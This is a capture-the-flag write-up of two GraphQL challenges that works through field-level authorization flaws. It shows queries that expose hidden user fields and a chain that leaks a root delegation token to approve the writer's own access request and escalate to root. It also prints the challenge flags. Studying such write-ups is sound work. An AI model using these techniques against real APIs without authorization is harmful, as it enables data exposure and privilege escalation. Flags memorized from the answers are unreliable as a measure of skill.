---
id: "EX-D069C3"
title: "Arclight 1 and 2"
date: "2026-10-11"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: api
field: api
summary: "Two GraphQL exercises examined access to user data and the authorization boundary around access requests."
tags: ["graphql","authorization","api"]
status: ended
draft: false
challengeNumber: 2
---

**Category:** API  
**Vulnerability:** GraphQL Excessive Data Exposure / Broken Field-Level Authorization  
**Flag:** `KPMG_CTF{h1dd3n_f13ld_n0t_s0_h1dd3n}`

## 1. Reconnaissance

The challenge description hinted that the UI only displays selected information, while the underlying API might return more data.

I registered a normal account (`testuser123`) and logged into the staff portal.

The dashboard had multiple sections: Directory, Projects, Travel, Developer, and Console.

The Directory section only showed:

```
[
  {
    "entries": 5,
    "team": "Staff Directory"
  }
]
```

The Developer section revealed that an internal **GraphQL API** was running at `/graphql`. There was also a built-in query console at `/console`.

**Screenshot:** Dashboard Directory and Developer sections.

## 2. GraphQL Introspection

I first tried GraphQL introspection to enumerate the available queries and fields.

```
{
  __schema {
    queryType {
      name
      fields {
        name
        type {
          name
          kind
          ofType {
            name
            kind
          }
        }
      }
    }
  }
}
```

The server responded:

```
{
  "error": "Introspection is not allowed for your role"
}
```

This confirmed that schema introspection was restricted for my account. However, normal GraphQL queries could still work.

**Screenshot:** Introspection query and error response.

## 3. Enumerating Users

The console already provided a sample query to retrieve users.

```
{
  users {
    id
    username
    email
  }
}
```

Executing it returned five staff records with their IDs, usernames, and emails.

This showed that the API exposed individual staff information even though the Directory UI only displayed the total count.

**Screenshot:** User enumeration query and response.

## 4. Checking Additional Fields

Since GraphQL allows clients to request specific fields, I tested whether the user objects exposed a `role` field.

```
{
  users {
    id
    username
    email
    role
  }
}
```

The query succeeded and revealed that `k.mercer` (ID 1) was an `admin`, while the remaining accounts had the `user` role.

**Screenshot:** Query showing the users and their roles.

## 5. Flag Extraction

I then tested whether the user object contained a `flag` field.

```
{
  users {
    id
    username
    role
    flag
  }
}
```

The API accepted the query and returned the flag directly in the administrator's record.

```
{
  "flag": "KPMG_CTF{h1dd3n_f13ld_n0t_s0_h1dd3n}",
  "id": 1,
  "role": "admin",
  "username": "k.mercer"
}
```

The other users had `null` in their `flag` fields.

**Screenshot:** Final GraphQL query and response containing the flag.

## 6. Conclusion

The vulnerability was **GraphQL Excessive Data Exposure caused by missing field-level authorization**.

Although introspection was disabled for normal users, the API still allowed us to request sensitive fields directly.

The frontend only displayed limited directory information, but the backend did not enforce equivalent restrictions on the `flag` field.

This allowed me to retrieve the administrator's flag using a normal account, without authentication bypass or privilege escalation.

**Flag:** `KPMG_CTF{h1dd3n_f13ld_n0t_s0_h1dd3n}`


# Arclight - 2

**Category:** API  
**Vulnerability:** GraphQL Broken Field-Level Authorization / Privilege Escalation  
**Flag:** `KPMG_CTF{3-C7pnwMMbpSNG39z05qxr4w5FXVLE9wwKER6e6nYZs}`

## 1. Reconnaissance

I registered and logged in using the credentials `user:password`.

The dashboard showed my username as `user` with the role `standard`. It also mentioned that elevated access required an access-request workflow.

The dashboard linked to `/static/ops.js`, which exposed the GraphQL endpoint (`POST /graphql`) and its supported operations:

- `me` — current user details
    
- `staff(id)` — staff information
    
- `delegation(id)` — delegation records (owner-only)
    
- `createAccessRequest(tier)` — request elevated access
    
- `approveRequest(id, sponsor)` — approve access requests
    
- `rootVault` — root-only resource
    

This suggested that obtaining root access through the approval workflow was necessary.

**Screenshot:** Dashboard and `ops.js` showing the operations.

## 2. Testing API Access

I captured the authenticated `POST /graphql` request in Burp Suite and sent it to Repeater.

First, I queried:

```
{ me { username role } }
```

The response confirmed `username: user` and `role: standard`.

I then tested the restricted endpoint:

```
{ rootVault }
```

It returned:

```
root access required
```

This confirmed that my standard account couldn't access the vault directly.

**Screenshot:** Burp response showing `root access required`.

## 3. Creating an Access Request

From `ops.js`, I found the `createAccessRequest` mutation and submitted:

```
mutation {
  createAccessRequest(tier: "root") {
    id requester tier status
  }
}
```

The response returned:

```
{
  "id": 5001,
  "requester": "user",
  "status": "pending",
  "tier": "root"
}
```

The root access request was created but required approval.

I tried approving request `5001` using `user` as the sponsor:

```
mutation {
  approveRequest(id: 5001, sponsor: "user") {
    id status
  }
}
```

The API rejected it with:

```
sponsor is not a privileged delegation
```

This indicated that approval required a privileged delegation rather than an ordinary username.

**Screenshots:** Successful access request and failed approval.

## 4. Investigating Delegations

I queried `delegation(id: 1)` and then used GraphQL aliases to test IDs 1–5 together.

All returned `null`.

Next, I enumerated staff records using `staff(id)` for IDs 1–5.

The API returned:

|ID|Username|Team|
|---|---|---|
|1|k.mercer|platform|
|2|t.okafor|support|
|3|j.vance|design|
|4–5|null|—|

I also tried `k.mercer` as the approval sponsor, but received the same delegation error.

GraphQL introspection using `__type` was blocked with HTTP 400, so I continued testing fields directly.

**Screenshot:** Staff enumeration showing `k.mercer`.

## 5. Discovering the Hidden Field

I tested whether the staff object exposed a nested delegation:

```
{
  staff(id: 1) {
    id username team
    delegation {
      id owner tier token
    }
  }
}
```

The query failed, but the error revealed a valid field name:

```
Cannot query field 'delegation' on type 'Staff'.
Did you mean 'delegations'?
```

I changed `delegation` to `delegations`:

```
{
  staff(id: 1) {
    id username team
    delegations {
      id owner tier token
    }
  }
}
```

This successfully returned:

```
{
  "id": 101,
  "owner": "k.mercer",
  "tier": "root",
  "token": "929cef4d33a71520"
}
```

Although the standalone delegation operation was described as owner-only, the nested `staff.delegations` field exposed a root delegation token.

This was the main authorization flaw.

**Screenshots:** GraphQL field suggestion error and successful query exposing the root delegation token.

## 6. Privilege Escalation

Using the exposed token, I approved my pending root access request:

```
mutation {
  approveRequest(
    id: 5001
    sponsor: "929cef4d33a71520"
  ) {
    id status
  }
}
```

The API returned:

```
{
  "id": 5001,
  "status": "approved"
}
```

The response also contained a new `Set-Cookie` header.

I copied the new session value and replaced the old `session` cookie in Burp Repeater. The new signed session contained the `root` role.

**Screenshot:** Successful approval with `status: approved` and the new session header.

## 7. Flag Extraction

With the updated session cookie, I queried:

```
{
  me {
    username role
  }
  rootVault
}
```

The response confirmed:

```
{
  "me": {
    "role": "root",
    "username": "user"
  },
  "rootVault": "KPMG_CTF{3-C7pnwMMbpSNG39z05qxr4w5FXVLE9wwKER6e6nYZs}"
}
```

**Screenshot:** Final Burp request and response containing the flag.

## 8. Conclusion

The vulnerability was **broken field-level authorization in GraphQL**.

The application restricted direct delegation access but exposed privileged delegation tokens through the nested `staff.delegations` field.

By using GraphQL validation errors to discover the field, I retrieved a root delegation token, approved my own access request, and received a root-level session.

This allowed me to access `rootVault` without administrator credentials.

**Flag:** `KPMG_CTF{3-C7pnwMMbpSNG39z05qxr4w5FXVLE9wwKER6e6nYZs}`

![Pasted image 20261011083302](/experiments/vault-kpmg-api-2-arclight-1-2/Pasted%20image%2020261011083302.png)

## 7. Conclusion

The vulnerability was caused by **broken field-level authorization in GraphQL**.

The application restricted direct access to delegation records but exposed privileged delegation tokens through the nested `staff.delegations` field.

Using GraphQL validation errors, I discovered the hidden field, extracted a root delegation token, approved my own access request, and received an elevated session.

This allowed me to access the root-only vault without knowing any administrator credentials.

**Flag:** `KPMG_CTF{3-C7pnwMMbpSNG39z05qxr4w5FXVLE9wwKER6e6nYZs}`